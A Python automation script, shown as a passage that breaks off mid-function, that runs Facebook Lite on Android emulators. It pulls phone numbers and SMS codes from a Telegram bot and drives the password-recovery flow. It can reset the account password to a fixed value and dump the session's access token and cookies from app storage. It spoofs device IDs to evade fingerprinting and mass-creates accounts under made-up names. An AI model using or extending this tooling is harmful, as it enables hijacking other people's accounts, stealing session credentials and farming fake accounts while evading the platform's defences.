"""otp_v4.py — OTP Lab v4: TG bot numbers -> Facebook Lite on the emulator -> OTP.

Same contract as otp_v2 (numbers and codes come from the TG bot, rows in data/, one JSON
line per event on stdout) but the client is the *app* on a redroid/AVD device instead of a
desktop browser — no Playwright, no VPN swap, one device slot per worker.

Per number:
    pm clear com.facebook.lite -> launch -> "Forgot password?"
    -> number -> Continue
        confirmable  -> SMS radio (or "Try another way" -> SMS) -> Continue
        send-code    -> Continue ("We'll send you a code")
        sms-spent / no-account / meta-login -> record the state and move on
    -> resend at --first-wait, then every --resend-every, hard cap --max-wait
    -> OTP from the owning TG account -> row -> app data reset -> next number

Usage:
    .venv/bin/python otp_v4.py --devices 172.17.0.3:5555,172.17.0.4:5555 \
        --accounts tg_1,tg_2 --reset app --max-otp 20
    .venv/bin/python otp_v4.py --devices emulator-5556 --accounts tg_3 --numbers +39...,+39...
"""
from __future__ import annotations

import argparse
import fcntl
import secrets
import random
import json
import os
import re
import sys
import threading
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parent
sys.path.insert(0, str(ROOT))
sys.path.insert(0, str(ROOT / "re" / "fb_lite"))          # lite_flow: adb primitives
import lite_flow as L                                     # noqa: E402
import export_session as X                                # noqa: E402  (PropertiesStore parser)
from fast_ui import FastUI as FUI                         # noqa: E402  (persistent adb shell)
from lite_signup import fill_field, pick_birthday          # noqa: E402  (signup form helpers)

OUT = ROOT / "data" / "otp_v4.json"
USED = ROOT / "data" / "otp_v4_used.json"
ACCTS = ROOT / "data" / "otp_v4_accounts.json"
CODES = ROOT / "data" / "otp_v4_codes.json"
LEASES = ROOT / "data" / "otp_v4_leases.json"
LEASE_MAX_AGE = 45 * 60          # a lease older than this is considered abandoned
STOP = ROOT / "data" / "otp_v4.stop"

NEW_PW = "Zaq12wsx!farm"      # only used with --recover
FIRST_WAIT = 35.0
RESEND_EVERY = 40.0
MAX_WAIT = 180.0
MAX_RESENDS = 4

LOCK = threading.Lock()
CLAIMED_PROXIES: set = set()
OK_COUNT = [0]
TRIED = [0]


# --------------------------------------------------------------------- io
def log(msg: str, **kw) -> None:
    print(json.dumps({"ts": int(time.time()), "msg": msg, **kw}), flush=True)


def _read(path: Path, default):
    try:
        return json.loads(path.read_text())
    except Exception:                                     # noqa: BLE001
        return default


def add_row(**row) -> None:
    with LOCK:
        cur = _read(OUT, {"status": "running", "rows": []})
        cur.setdefault("rows", []).append(row)
        OUT.parent.mkdir(parents=True, exist_ok=True)
        OUT.write_text(json.dumps(cur, indent=2))


def save(**patch) -> dict:
    with LOCK:
        cur = _read(OUT, {"status": "idle", "rows": []})
        cur.update(patch)
        OUT.parent.mkdir(parents=True, exist_ok=True)
        OUT.write_text(json.dumps(cur, indent=2))
        return cur


def used_read() -> set:
    return set(_read(USED, []))


def used_add(phone: str) -> None:
    with LOCK:
        rows = _read(USED, [])
        if phone not in rows:
            rows.append(phone)
            USED.write_text(json.dumps(rows))


def verify_session(rec: dict) -> str:
    """graph + web probe: verified | checkpoint | confirm | invalid."""
    try:
        from curl_cffi import requests as cr
    except Exception:                                              # noqa: BLE001
        return "unverified"
    try:
        g = cr.get("https://graph.facebook.com/me",
                   params={"access_token": rec.get("access_token", ""), "fields": "id,name"},
                   impersonate="chrome", timeout=25)
        if g.status_code == 200:
            rec["name"] = g.json().get("name") or rec.get("name", "")
            return "verified"
        t = g.text.lower()
        if "checkpoint" in t:
            return "checkpoint"
        if "459" in t or "confirm" in t or "invalid" in t:
            return "confirm"
    except Exception:                                              # noqa: BLE001
        pass
    return "unverified"


# ------------------------------------------------------------ telegram broker
class BrokerTG:
    """Drop-in for TgNumbers that talks to tg_broker.py (N workers, 6 sessions)."""

    def __init__(self, url: str):
        self.url = url.rstrip("/")

    def _post(self, path: str, payload: dict, timeout: float = 30) -> dict:
        import urllib.request
        req = urllib.request.Request(self.url + path, data=json.dumps(payload).encode(),
                                     headers={"Content-Type": "application/json"})
        opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
        with opener.open(req, timeout=timeout) as r:
            return json.loads(r.read() or b"{}")

    def get_number(self) -> dict:
        d = self._post("/number", {})
        if d.get("error"):
            raise RuntimeError(d["error"])
        return {"number": d["number"], "full_number": d.get("full_number", "")}

    def wait_code(self, number: str, timeout_s: float = 60, since: float = 0.0) -> str:
        d = self._post("/code", {"number": number, "timeout": timeout_s, "since": since},
                       timeout=max(30, timeout_s + 15))
        otp = d.get("otp") or ""
        if not otp:
            raise TimeoutError("no OTP")
        return otp

    def done(self, number: str) -> None:
        try:
            self._post("/done", {"number": number}, timeout=24)
        except Exception:                                        # noqa: BLE001
            pass


# ------------------------------------------------------------------ OTP store
def store_code(number: str, otp: str, row: dict) -> None:
    """OTP-only mode: append number|otp|session|device|time (dedupe by number+code)."""
    with LOCK:
        rows = _read(CODES, [])
        if any(r.get("number") == number and r.get("otp") == otp for r in rows):
            return
        rows.append({"number": number, "otp": otp,
                     "session": row.get("account", ""), "device": row.get("device", ""),
                     "state": row.get("state", ""), "ts": int(time.time())})
        CODES.parent.mkdir(parents=True, exist_ok=True)
        CODES.write_text(json.dumps(rows, indent=2))
        csv = CODES.with_suffix(".csv")
        csv.write_text("\n".join(f"{r['number']},{r['otp']},{r['session']},{r['device']},{r['ts']}"
                                 for r in rows) + "\n")


# -------------------------------------------------------------- number leases
# A number is *held* from the moment the bot assigns it until its OTP is resolved. Releasing
# it early (or asking for a new one while it waits) loses the code: the bot keeps delivering
# to the number, not to whoever asked second. Leases are per device and survive a restart.
def lease_read() -> dict:
    return _read(LEASES, {})


def lease_write(data: dict) -> None:
    with LOCK:
        LEASES.parent.mkdir(parents=True, exist_ok=True)
        LEASES.write_text(json.dumps(data, indent=2))


def lease_set(dev: str, session: str, number: str, full: str, state: str = "assigned",
              since: float = 0) -> None:
    data = lease_read()
    data[dev] = {"device": dev, "session": session, "number": number, "full": full,
                 "state": state, "since": since or time.time(),
                 "updated": time.time()}
    lease_write(data)


def lease_patch(dev: str, **kw) -> None:
    data = lease_read()
    if dev in data:
        data[dev].update(kw)
        data[dev]["updated"] = time.time()
        lease_write(data)


def lease_clear(dev: str) -> None:
    data = lease_read()
    if data.pop(dev, None) is not None:
        lease_write(data)


# ------------------------------------------------------------ account store
def store_account(rec: dict, row: dict) -> None:
    """Append/merge a recovered session into data/otp_v4_accounts.json (dedupe by uid)."""
    with LOCK:
        rows = _read(ACCTS, [])
        cur = next((r for r in rows if r.get("uid") == rec["uid"]), None)
        payload = dict(rec)
        payload.update({"phone": row.get("phone", ""), "otp": row.get("otp", ""),
                        "password": NEW_PW if row.get("status") == "account" else "",
                        "device": row.get("device", ""), "account": row.get("account", ""),
                        "created_at": row.get("ts") or int(time.time())})
        if cur:
            cur.update({k: v for k, v in payload.items() if v})
        else:
            rows.append(payload)
        ACCTS.parent.mkdir(parents=True, exist_ok=True)
        ACCTS.write_text(json.dumps(rows, indent=2))


# ------------------------------------------------------------- claim guard
CLAIMS = []          # keep the handles alive for the process lifetime


def claim(kind: str, name: str):
    """Exclusive flock per device / per TG session.

    Two `otp_v4` runs sharing a device fight over the screen; two sharing a
    telethon session corrupt the SQLite session ("no authorized TG session").
    """
    path = ROOT / "data" / f"otp_v4.{kind}.{re.sub(r'[^A-Za-z0-9_.-]', '_', name)}.lock"
    path.parent.mkdir(parents=True, exist_ok=True)
    fh = open(path, "w")
    try:
        fcntl.flock(fh, fcntl.LOCK_EX | fcntl.LOCK_NB)
    except OSError:
        fh.close()
        return None
    fh.write(str(os.getpid()))
    fh.flush()
    CLAIMS.append(fh)
    return fh


# ------------------------------------------------------------------ device
# Terminal screens. Every classification is a substring of the *joined* text set, so one
# dump answers "where are we?" for every branch and no branch can silently fall through.
SCREENS = {
    "login":        ("forgot password?",),
    "language":     ("english (us)", "español", "italiano"),
    "no-profile":   ("doesn't have a facebook profile", "first, use instagram"),
    "find":         ("find your account", "enter your mobile number", "search by email"),
    "not-found":    ("couldn't find your account",),
    "picker":       ("choose your account",),
    "way":          ("choose a way to confirm", "choose a way to log in"),
    "sms-spent":    ("available again tomorrow", "sms will be available", "no sms left"),
    "sms-blocked":  ("can't send sms", "cannot send sms", "can\u2019t send sms", "unable to send sms"),
    "code":         ("enter code", "we sent a code", "we'll send you a code",
                     "confirmation code", "5-digit code"),
    "need-code":    ("you'll need to enter a code", "enter a code"),
    "passkey":      ("sign in another way", "passkey"),
    "signin":       ("try another way",),
    "captcha":      ("enter the letters and numbers", "letters and numbers"),
    "checkpoint":   ("upload a verification selfie", "confirm your identity", "we need to confirm",
                     "confirm it's you", "help us confirm"),
    "confirm-mail": ("confirmemail",),
    "password":     ("create a new password", "create a password", "new password"),
    "devices":      ("logout of some devices",),
    "cookies":      ("allow all cookies", "decline optional cookies", "only allow essential cookies"),
    "save-info":    ("save login info",),
    "blocked":      ("temporarily blocked", "too many attempts", "try again later",
                     "something went wrong", "you're restricted"),
    "signup-name":  ("what's your name",),
    "signup-dob":   ("what's your birthday",),
    "signup-sex":   ("what's your gender",),
    "signup-phone": ("mobile number", "phone number"),
    "terms":        ("terms and policies", "i agree"),
    "feed":         ("what's on your mind", "edit profile", "find friends"),
    "home":         ("webview browser tester", "contacts", "camera", "search home",
                     "settings", "launcher"),
}


class Device:
    """One emulator slot, driven through a persistent adb shell (see re/fb_lite/fast_ui.py).

    All waiting is condition-based: no `sleep(8)` between steps, a step ends the moment the
    next screen is on. That is where the old per-number time went.
    """

    def __init__(self, serial: str):
        self.s = serial
        self.tag = serial.replace(":", "_")
        self.ui = FUI(serial)
        self.t0 = time.time()
        self.force_reset = False

    # -- primitives
    def scr(self) -> str:
        return self.ui.screen()

    # most specific first: "CREATE NEW ACCOUNT" also appears on the not-found screen, so a
    # plain dict-order scan used to call every dead number "login" and burn the whole budget.
    PRIORITY = ("no-profile", "not-found", "sms-spent", "picker", "way", "need-code", "code",
                "captcha", "checkpoint", "confirm-mail", "password", "devices", "cookies",
                "save-info", "blocked", "login", "find", "signup-name", "signup-dob",
                "signup-sex", "signup-phone", "terms", "feed", "passkey", "signin", "language")

    def which(self) -> str:
        body = self.scr()
        for name in self.PRIORITY:
            if any(k in body for k in SCREENS[name]):
                return name
        return "unknown"

    def tap(self, needle: str, exact: bool = False) -> bool:
        ok = self.ui.tap(needle, fuzzy=not exact)
        log(f"  tap {needle!r}: {'ok' if ok else 'MISS'}")
        return ok

    def tap_fuzzy(self, needle: str) -> bool:
        return self.ui.tap(needle, fuzzy=True)

    def fill(self, desc: str, value: str) -> bool:
        return self.ui.type_into(desc, value)

    INAPP_NO = ("don't allow", "don\u2019t allow", "deny", "not now", "cancel", "no thanks",
                "decline optional cookies", "only allow essential cookies", "skip")

    def dismiss_inapp(self) -> bool:
        hit = False
        for n in self.ui.nodes():
            lab = (n["text"] or n["desc"] or "").strip().lower().replace("\u2019", "'")
            if lab in self.INAPP_NO and "button" in n["class"].lower():
                self.ui.tap_xy(n["cx"], n["cy"])
                hit = True
                break
        if hit:
            log("  dismissed in-app prompt")
            time.sleep(0.25)
        return hit

    def tap_until(self, needle: str, target: str, timeout: float = 12) -> bool:
        """Tap, dismiss whatever pops on top, and stop the moment `target` is on screen."""
        end = time.time() + timeout
        while time.time() < end:
            if self.dismiss_inapp():
                continue
            if target in self.scr():
                return True
            self.ui.tap(needle)
            time.sleep(0.8)
        return target in self.scr()

    def clear_promo(self) -> bool:
        """The 'Birthdays / providing your birthday…' sheet only closes on BACK."""
        if "providing your birthday" in self.scr() or "learn more about how we use" in self.scr():
            self.ui.key(4)
            time.sleep(0.6)
            return True
        return False

    def settle(self, secs: float = 0) -> str:
        """Wait for a *stable, known* screen instead of sleeping a fixed amount."""
        end = time.time() + (secs or 12)
        last = ""
        while time.time() < end:
            if self.clear_promo():
                continue
            if self.dismiss_inapp():
                continue
            cur = self.which()
            if cur not in ("unknown", "language") or cur == last:
                return cur
            last = cur
            time.sleep(0.3)
        return self.which()

    # -- reset / entry
    def prep(self, timeout: float = 14) -> bool:
        """Dismiss whatever sits on top (contacts prompt, language sheet) and wait until the
        login screen is *stable* — two consecutive clean polls — so the next tap lands."""
        end = time.time() + timeout
        stable = 0
        while time.time() < end:
            if self.dismiss_inapp():
                stable = 0
                continue
            body = self.scr()
            if "forgot password" in body or "create new account" in body:
                stable += 1
                if stable >= 2:
                    return True
            else:
                stable = 0
            time.sleep(0.3)
        return False

    def reset_app(self) -> None:
        old = time.time()
        self.ui.sh(f"pm clear {L.PKG}; am start -W -n {L.PKG}/.MainActivity >/dev/null 2>&1")
        self.ui.dump(force=True)
        if not self.prep():
            self.tap("Use another profile")
            self.prep(8)
        log(f"  reset {time.time() - old:.1f}s")

    def goto_login(self) -> bool:
        if self.ui.wait("create new account", 6):
            return True
        for _ in range(3):
            if "use another profile" in self.scr():
                self.tap("Use another profile")
            else:
                self.ui.key(4)
            if self.ui.wait("create new account", 3):
                return True
        return False

    # -- recovery probe (state machine: drives whatever screen shows up to the code screen)
    TERMINAL = ("no-account", "not-found", "sms-spent", "captcha", "blocked", "checkpoint",
                "confirm-mail", "code", "need-code")

    def rotate_identity(self) -> str:
        """Cheap identity switch between numbers.

        ANDROID_ID is writable at runtime on redroid and apps re-read it after a restart, so
        clearing FB Lite + GMS gives a fresh android_id, fresh GAID/GSF and a fresh install id.
        Model/fingerprint/build cannot change without re-baking the image (container recreate).
        """
        new_id = secrets.token_hex(8)
        self.ui.sh(f"settings put secure android_id {new_id}")
        self.ui.sh("pm clear com.facebook.lite")
        self.ui.sh("pm clear com.google.android.gms")
        self.ui.sh(f"am start -W -n {L.PKG}/.MainActivity >/dev/null 2>&1")
        time.sleep(2.5)
        self.force_reset = True
        log(f"  identity rotated: android_id={new_id}")
        return new_id

    def ensure_app(self) -> bool:
        """Cheap guard: is FB Lite the focused window? dumpsys costs ~50 ms, a dump ~1.9 s."""
        out = self.ui.sh("dumpsys window 2>/dev/null | grep -m1 mCurrentFocus")
        if L.PKG in out:
            return True
        if "com.google.android.gms" in out:            # Google assisted-sign-in overlay
            self.ui.key(4)
            time.sleep(0.4)
        log(f"  app not focused ({out.strip()[:60]!r}) — relaunching")
        self.ui.sh(f"am start -W -n {L.PKG}/.MainActivity >/dev/null 2>&1")
        time.sleep(1.0)
        return False

    def swap_number(self, number: str) -> None:
        """OTP-only: walk back to the identify screen and retype — no pm clear, no cold start.

        Each BACK is cheap; we detect the target screen by "can I type into the number field",
        which the fill() dump already answers, instead of dumping for state first.
        """
        self.ensure_app()
        for _ in range(2):
            if self.fill("mobile number", number):
                time.sleep(0.25)
                self.ui.tap("continue")
                return
            self.ui.key(4)
            time.sleep(0.3)
            self.ensure_app()
        # last resort: tap "forgot password" from the login screen, then type
        if self.ui.tap("forgot password"):
            time.sleep(0.4)
            self.fill("mobile number", number)
            self.ui.tap("continue")

    def probe(self, number: str, budget: float = 60, fast: bool = False) -> str:
        if getattr(self, "force_reset", False):
            self.force_reset = False
            fast = False
        if fast:
            self.swap_number(number)
            filled = True
        else:
            self.reset_app()
        deadline = time.time() + budget
        filled = False
        unknown = 0
        while time.time() < deadline:
            if self.clear_promo() or self.dismiss_inapp():
                continue
            st = self.which()
            if st == "find":
                if not filled:
                    self.fill("mobile number", number)
                    filled = True
                    time.sleep(0.3)
                    continue
                if not (self.ui.tap("continue") or self.ui.tap("next")):
                    time.sleep(0.6)
                time.sleep(1.0)
                continue
            if st == "login":
                if self.dismiss_inapp():
                    continue
                if not self.ui.tap("forgot password"):
                    for n in self.ui.nodes():                 # coordinate fallback
                        if "forgot" in f"{n['text']} {n['desc']}".lower():
                            self.ui.tap_xy(n["cx"], n["cy"])
                            break
                time.sleep(0.8)
                continue
            if st == "language":
                self.ui.tap("english (us)")
                time.sleep(0.4)
                continue
            if st == "picker":
                if self.pick_account():
                    self.settle(4)
                else:
                    self.ui.key(4)
                    time.sleep(0.6)
                continue
            if st == "way":
                self.pick_sms()
                self.ui.tap("continue")
                self.settle(5)
                continue
            if st == "not-found":
                return "no-account"
            if st == "sms-spent":
                return "sms-spent"
            if st == "captcha":
                log("  captcha on identify — skipping number")
                return "captcha"
            if st == "blocked":
                return "blocked"
            if st == "home":
                self.ensure_app()
                self.ui.tap("forgot password")
                unknown = 0
                continue
            if st.startswith("signup-"):
                log(f"  {number} is unknown to FB — it opened the signup form")
                return st
            if st == "signin":
                self.ui.tap("try another way")
                self.settle(4)
                continue
            if st == "passkey":
                self.ui.key(4)                              # back to the password/SMS options
                time.sleep(0.8)
                if "sign in another way" in self.scr():
                    self.ui.tap("try another way") or self.ui.tap("other way")
                continue
            if st == "need-code":
                self.ui.tap("try again")
                self.settle(4)
                return "send-code"
            if st == "code":
                # already on the code screen: do NOT press Continue there (that raises
                # "You'll need to enter a code to continue") — just wait for the SMS
                return "code-ready"
            if st == "no-profile":
                return "no-account"
            if st == "unknown":
                if "mCurrentFocus" in self.scr() or L.PKG not in self.ui.sh(
                        "dumpsys window 2>/dev/null | grep -m1 mCurrentFocus"):
                    if self.ensure_app():
                        pass
                    unknown = 0
                    continue
                unknown += 1
                if unknown <= 3:
                    log(f"  probe unknown screen: {self.scr()[:90]!r}")
                if unknown in (4, 8):
                    self.ui.key(4)                      # kick a stuck/empty screen once or twice
                if unknown > 14:
                    log("  probe stuck — abandoning number")
                    return "stuck"
                time.sleep(0.7)
                continue
            unknown = 0
            time.sleep(0.4)
        st = self.which()
        if st == "code":
            return "confirmable"
        log(f"  probe budget exhausted on {st}")
        return st if st != "unknown" else "other"

    def pick_account(self) -> bool:
        for n in self.ui.nodes():
            d = (n["desc"] or n["text"] or "").strip()
            low = d.lower()
            if "button" not in n["class"].lower() or not d:
                continue
            if low in ("back", "continue", "cancel", "try another way"):
                continue
            self.ui.tap_xy(n["cx"], n["cy"])
            log(f"  picked account {d[:22]!r}")
            time.sleep(1.2)
            if "choose your account" in self.scr() and "continue" in self.scr():
                self.ui.tap("continue")
                time.sleep(1.2)
            return True
        return False

    # -- channel + resend
    def pick_sms(self) -> bool:
        for _ in range(2):
            for n in self.ui.nodes():
                hay = f"{n['desc']} {n['text']}".lower().replace("\u2019", "'")
                if not any(k in hay for k in ("sms", "text message", "message")):
                    continue
                if "whatsapp" in hay or "password" in hay:
                    continue
                self.ui.tap_xy(n["cx"], n["cy"])
                log(f"  sms option {(n['desc'] or n['text'])[:22]!r}")
                time.sleep(0.4)
                return True
            if not self.ui.tap("try another way"):
                break
            self.settle(3)
        return False

    def resend_burst(self, rounds: int = 4, gap: float = 3.0, probe_code=None) -> str:
        """Tap resend `rounds` times, but stop as soon as the bot has the code.

        `probe_code(timeout)` returns the OTP or "" — checked between taps, so a code that
        lands on the first tap costs ~1 s instead of the whole burst.
        """
        for i in range(rounds):
            sent = self.resend()
            log(f"  resend burst {i + 1}/{rounds}" + ("" if sent else " (no new SMS)"))
            if probe_code:
                code = probe_code(0.4)
                if code:
                    return code
            if not sent:
                break
            time.sleep(gap)
        return ""

    def resend(self) -> bool:
        """Ask for a new SMS — and press Continue on the channel sheet that follows.

        FB's flow is two taps: "Didn't get a code?" → *Choose a way to confirm* sheet (SMS
        preselected) → **Continue**. Only the Continue actually triggers the send, so a
        worker that taps just the link sits on the sheet forever. This handles both cases:
        the sheet already being open, and the sheet opening as a result of the link tap.
        """
        body = self.scr()                                  # one dump, reused below
        if "you'll need to enter a code" in body or "enter a code to continue" in body:
            if self.ui.tap("try again"):                   # FB's own "resend" control
                time.sleep(0.8)
                log("  need-code → TRY AGAIN (SMS re-sent)")
                return True
            return False
        if "choose a way" in body:
            if not self.ui.tap("continue"):
                self.pick_sms()
                self.ui.tap("continue")
            time.sleep(0.5)
            log("  channel sheet → Continue (SMS re-sent)")
            return True
        if ("can't send sms" in body or "cannot send sms" in body
                or "can\u2019t send sms" in body):
            log("  FB refuses SMS for this number right now — stop hammering")
            return False
        if "available again tomorrow" in body or "sms will be available" in body:
            log("  SMS quota spent for this number")
            return False

        self.ui.sh("input swipe 540 1700 540 1100 200")
        hit = (self.tap_fuzzy("get a code") or self.tap_fuzzy("get the code")
               or self.tap_fuzzy("resend") or self.tap_fuzzy("didn"))
        if not hit:
            log("  resend link missing")
            return False
        time.sleep(0.45)
        body = self.scr()
        if "can't send sms" in body or "cannot send sms" in body or "can\u2019t send sms" in body:
            log("  FB refuses SMS for this number right now")
            return False
        if "choose a way" in body:                          # sheet opened — send it
            if not self.ui.tap("continue"):
                self.pick_sms()
                self.ui.tap("continue")
            time.sleep(0.5)
            log("  picker → Continue (SMS re-sent)")
        return True

    def enter_code(self, code: str) -> bool:
        if self.ui.type_into("code", code) or self.fill("enter code", code):
            self.ui.tap("continue")
            self.settle(10)
            return True
        return False

    def _pick_birthday(self, dob: str = "1996-11-12") -> bool:
        y, m, d = (int(x) for x in dob.split("-"))
        def age_of(n) -> int:
            m = re.search(r"\((\d+)\s*years? old\)", f"{n['text']} {n['desc']}", re.I)
            return int(m.group(1)) if m else 0

        row = next((n for n in self.ui.nodes() if "birthday (" in f"{n['text']} {n['desc']}".lower()), None)
        if row and age_of(row) >= 13:
            return True                                    # already set on a previous pass
        for n in self.ui.nodes():
            if "birthday (" in f"{n['text']} {n['desc']}".lower() and "button" in n["class"].lower():
                self.ui.tap_xy(n["cx"], n["cy"])
                break
        time.sleep(1.0)
        fields = []
        for _ in range(4):
            fields = sorted([n for n in self.ui.nodes() if "EditText" in n["class"]],
                            key=lambda n: n["cx"])
            if len(fields) >= 3:
                break
            time.sleep(0.5)
        if len(fields) < 3:
            log("  birthday dialog did not open")
            return False
        self.ui.sh(f"input tap {fields[0]['cx']} {fields[0]['cy']}; input text {y}")
        fields = sorted([n for n in self.ui.nodes() if "EditText" in n["class"]], key=lambda n: n["cx"])
        self.ui.sh(f"input tap {fields[2]['cx']} {fields[2]['cy']}; input text {d:02d}")
        for _ in range(3):
            for n in self.ui.nodes():
                if (n["text"] or "") == "Set" and n["class"].lower().endswith("button"):
                    self.ui.tap_xy(n["cx"], n["cy"])
                    break
            if self.ui.wait("what's your gender", 2) or "0 years old" not in self.scr():
                break
        body = self.scr()
        m = re.search(r"\((\d+)\s*years? old\)", body)
        ok = bool(m and int(m.group(1)) >= 13)
        log(f"  birthday {'ok' if ok else 'FAILED'}")
        return ok

    def signup(self, phone: str, budget: float = 70) -> bool:
        """CREATE-NEW-ACCOUNT state machine — resumable from any step FB drops us on."""
        log(f"{self.tag} {phone} signup")
        deadline = time.time() + budget
        name_done = False
        unknown = 0
        while time.time() < deadline:
            if self.clear_promo() or self.dismiss_inapp():
                continue
            st = self.which()
            if st in ("no-profile", "not-found", "no-account"):
                if not self.tap_fuzzy("create new account"):
                    log(f"  no CREATE NEW ACCOUNT on {st}")
                    return False
                self.settle(5)
                continue
            if st == "login":
                self.tap_until("create new account", "what's your name", 8)
                continue
            if st == "unknown":
                body = self.scr()
                unknown += 1
                if unknown <= 2:
                    log(f"  signup unknown screen: {body[:90]!r}")
                if "get started" in body:
                    self.tap("get started")
                elif "create a password" in body:
                    self.fill("password", NEW_PW)
                    self.ui.tap("next")
                elif unknown in (4, 8):
                    self.ui.key(4)
                elif unknown > 14:
                    log("  signup stuck — abandoning number")
                    return False
                time.sleep(0.6)
                continue
            unknown = 0
            if st == "signup-name":
                if not name_done:
                    self.fill("first name", random.choice(("Marta", "Elena", "Sofia", "Luca")))
                    self.fill("last name", random.choice(("Kovac", "Rossi", "Novak", "Bianchi")))
                    name_done = True
                    self.ui.tap("next")
                    self.settle(4)
                continue
            if st == "signup-dob":
                if not self._pick_birthday("1996-11-12"):
                    return False
                self.ui.tap("next")
                self.settle(4)
                continue
            if st == "signup-sex":
                self.tap("male")
                self.settle(2)
                self.ui.tap("next")
                self.settle(4)
                continue
            if st == "signup-phone":
                self.fill("mobile number", phone)
                self.ui.tap("next")
                self.settle(6)
                continue
            if st == "password":
                self.fill("password", NEW_PW)
                self.ui.tap("next")
                self.settle(6)
                continue
            if st == "terms":
                if not self.tap("i agree"):
                    self.ui.sh("input swipe 540 1800 540 900 250")
                    self.tap("i agree")
                time.sleep(0.8)
                continue
            if st in ("code", "need-code"):
                return True
            if st == "confirm-mail":
                return True
            if st in ("captcha", "checkpoint", "blocked", "sms-spent"):
                log(f"  signup hit {st}")
                return False
            time.sleep(0.4)
        log(f"  signup budget exhausted on {self.which()}")
        return False

    def recover(self, code: str, tg=None, full: str = "") -> dict:
        if not self.enter_code(code):
            return {}
        for _ in range(8):
            state = self.settle(8)
            if state == "password":
                self.fill("password", NEW_PW)
                self.ui.tap("continue")
                self.settle(8)
            elif state == "devices":
                self.tap("skip")
            elif state == "cookies":
                self.tap_fuzzy("only allow essential cookies") or self.tap_fuzzy("decline")
            elif state == "save-info":
                self.tap("not now")
            elif state == "checkpoint":
                log(f"{self.tag} checkpoint after login — trying SMS")
                self.tap("continue")
                self.settle(4)
                self.pick_sms()
                self.ui.tap("continue")
                code2 = ""
                if tg is not None:
                    try:
                        code2 = tg.wait_code(full, timeout_s=90)
                    except Exception:                          # noqa: BLE001
                        code2 = ""
                if not code2:
                    log(f"{self.tag} checkpoint needs a selfie — not clearable")
                    return {}
                self.enter_code(code2)
            elif state == "feed":
                break
            else:
                break
        return self.export_session()

    def export_session(self) -> dict:
        raw = self.ui.sh("su 0 cat /data/data/com.facebook.lite/files/PropertiesStore_v02 "
                         "|| cat /data/data/com.facebook.lite/files/PropertiesStore_v02", timeout=30)
        if not raw.strip():
            self.ui.sh("adb root >/dev/null 2>&1")               # best effort, usually already root
            raw = self.ui.sh("cat /data/data/com.facebook.lite/files/PropertiesStore_v02", timeout=30)
        if not raw.strip():
            log(f"{self.tag} no PropertiesStore (not logged in)")
            return {}
        p = X.parse_store(raw)
        aid = self.ui.sh("settings get secure android_id").strip()
        rec = {
            "uid": p.get("uid") or p.get("id") or "",
            "name": p.get("name", ""),
            "access_token": p.get("access_token", ""),
            "cookies": p.get("cookies", {}),
            "cookie_header": X.cookie_header(p.get("cookies", {})),
            "uuid": f"android-{aid}" if aid and aid != "null" else "",
            "android_id": aid,
            "serial": self.s,
            "model": self.ui.sh("getprop ro.product.model").strip(),
        }
        log(f"{self.tag} session uid={rec['uid']} cookies={list(rec['cookies'])}")
        return rec

    # -- one number
    def run_one(self, phone: str, full: str, tg, cfg, since: float = 0.0,
                resume_state: str = "") -> dict:
        t0 = time.time()
        row = {"phone": phone, "state": "", "ts": int(time.time()),
               "device": self.s, "account": cfg.get("session", "")}
        if resume_state and (resume_state in ("code", "confirmable", "send-code", "signup")
                             or "enter code" in self.scr()):
            # a restarted run picks the same number back up where it was: no new number,
            # and only codes that arrived after the lease started are accepted
            state = resume_state if resume_state in ("code", "confirmable", "send-code") else "send-code"
            log(f"{self.tag} resuming lease {phone} in state {state}")
        else:
            state = self.probe(phone, fast=bool(cfg.get("otp_only")))
        log(f"{self.tag} {phone} state={state} ({time.time() - t0:.0f}s)")

        otp_only = bool(cfg.get("otp_only"))
        if otp_only:
            if state in ("confirmable", "way"):
                for _ in range(3):
                    self.pick_sms()
                    self.ui.tap("continue")     # sheet's Continue — this is what sends
                    state = self.settle(8)
                    if state in ("code", "confirm-mail"):
                        break
            if state == "sms-blocked":
                row.update(state=state, status=state)
                log(f"  {phone}: FB blocked SMS for this number — next")
                return row
            if state == "code-ready":
                pass
            elif state not in ("code", "confirm-mail") and not any(
                    k in self.scr() for k in ("enter code", "we sent a code", "confirmation code")):
                log(f"  {phone}: no code screen ({state}) — next")
                row.update(state=state, status=state or "no-code-screen")
                return row
            def quick(timeout: float = 0.4) -> str:
                try:
                    return tg.wait_code(full, timeout_s=timeout, since=since)
                except Exception:                          # noqa: BLE001
                    return ""

            code = self.resend_burst(rounds=cfg.get("burst", 4),
                                     gap=cfg.get("burst_gap", 3), probe_code=quick)
            tail_end = time.time() + float(cfg.get("tail_wait", 12))
            while not code and time.time() < tail_end:
                code = quick(1.0)
            if code:
                row.update(state="code", status="ok", otp=code)
                log(f"{self.tag} {phone} OTP {code} (otp-only, {time.time() - t0:.0f}s)")
                store_code(phone, code, row)
                return row
            row.update(state="code", status="otp-timeout")
            log(f"{self.tag} {phone} no OTP after burst+tail ({time.time() - t0:.0f}s)")
            return row

        if state.startswith("signup-") and cfg.get("fallback") == "signup":
            if self.signup(phone, budget=60):
                state = "signup-code"
                row["state"] = "signup"
            else:
                row.update(state=state, status=state)
                return row
        if state in ("no-account", "other", "no-profile") and cfg.get("fallback") == "signup":
            if self.signup(phone):
                state = "signup-code"
                row["state"] = "signup"
            else:
                row.update(state=state, status=state)
                return row
        if state == "code-ready":
            row["state"] = "code"
        if state in ("blocked", "captcha", "sms-spent", "stuck", "sms-blocked"):
            row.update(state=state, status=state)
            return row

        if state == "confirmable" or state == "way":
            for _ in range(3):
                self.pick_sms()
                self.ui.tap("continue")
                state = self.settle(8)
                if state in ("code", "signup-code"):
                    break
                if state == "way":
                    self.tap("try another way")
                    self.settle(4)
                    continue
                break
        if state == "send-code":
            self.ui.tap("continue")
            self.settle(8)

        row["state"] = state if state != "signup-code" else "signup"
        if self.which() not in ("code",) and not any(k in self.scr() for k in ("enter code", "we sent a code")):
            row["status"] = row["state"] or "no-code-screen"
            return row

        t1 = time.time()
        resends = 0
        while time.time() - t1 < cfg["max_wait"]:
            window = cfg["first_wait"] if resends == 0 else cfg["resend_every"]
            try:
                code = tg.wait_code(full, timeout_s=window, since=since)
            except Exception:                                  # noqa: BLE001
                code = ""
            if code:
                row.update(status="ok", otp=code, resends=resends)
                log(f"{self.tag} {phone} OTP {code} ({time.time() - t0:.0f}s total)")
                if cfg.get("recover"):
                    rec = self.recover(code, tg=tg, full=full)
                    if rec.get("uid"):
                        rec["state"] = verify_session(rec)
                        log(f"{self.tag} session state={rec['state']}")
                        row["uid"] = rec["uid"]
